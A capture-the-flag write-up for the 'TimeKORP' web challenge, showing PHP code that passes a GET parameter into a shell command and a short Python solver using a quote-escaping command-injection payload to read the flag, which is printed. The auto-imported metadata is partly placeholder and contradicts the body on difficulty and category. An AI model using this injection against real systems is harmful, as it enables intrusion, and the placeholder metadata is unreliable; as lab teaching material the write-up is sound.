---
title: "TimeKORP"
contest: "cyber-apocalypse-2024"
year: "2024"
difficulty: "medium"
vuln_type: "web_rce"
attack_chain: "javascript → php"
key_payload: "|"
one_liner: "TimeKORP"
lesson: "|"
quality: "medium"
full_path: "cyber-apocalypse-2024-TimeKORP.full.md"
meta_path: "cyber-apocalypse-2024-TimeKORP.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "TimeKORP"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 3
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/hackthebox/cyber-apocalypse-2024/blob/main/web/[Very Easy] TimeKORP/README.md"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（cyber-apocalypse-2024）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: cyber-apocalypse-2024"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# TimeKORP

# TimeKORP

### Description:
* Are you ready to unravel the mysteries and expose the truth hidden within Korp's digital domain? Join the challenge and prove your prowess in the world of cybersecurity. Remember, time is money, but in this case, the rewards may be far greater than you imagine.

### Objective:
* Command Injection

### Difficulty:
* `Very Easy`

### Flag:
* `HTB{t1m3_f0r_th3_ult1m4t3_pwn4g3}`

### Challenge:

<p align='center'>
  <img src='assets/preview.png'>
</p>

# [__⏰ Time Factory__](#time-factory)

In [`controllers/TimeController.php`](challenge/controllers/TimeController.php), we see that the the application expects input through `$_GET`'s `format` value. If there isn't one it default to `'%H:%M:%S'` and then passes it to `TimeModel` and displays the invoked `getTime()` method to the view.
```javascript
<?php
class TimeController
{
    public function index($router)
    {
        $format = isset($_GET['format']) ? $_GET['format'] : '%H:%M:%S';
        $time = new TimeModel($format);
        return $router->view('index', ['time' => $time->getTime()]);
    }
}
```

In [`models/TimeModel.php`](challenge/models/), the function argument then constructs a variable called `command` which is later going to be passed to `exec`. Using the `format` GET parameter, we can escape the context of the `date` command and utilise command injection in order to get RCE. 

```php
<?php
class TimeModel
{
    public function __construct($format)
    {
        $this->command = "date '+" . $format . "' 2>&1";
    }

    public function getTime()
    {
        $time = exec($this->command);
        $res  = isset($time) ? $time : '?';
        return $res;
    }
}
```

### Solver:
```python
import requests

host, port = 'localhost', 1337
HOST = 'http://%s:%s/' % (host, port)

r = requests.get(HOST, params={ 'format': "'; cat /flag || '" })
print(r.text)
```
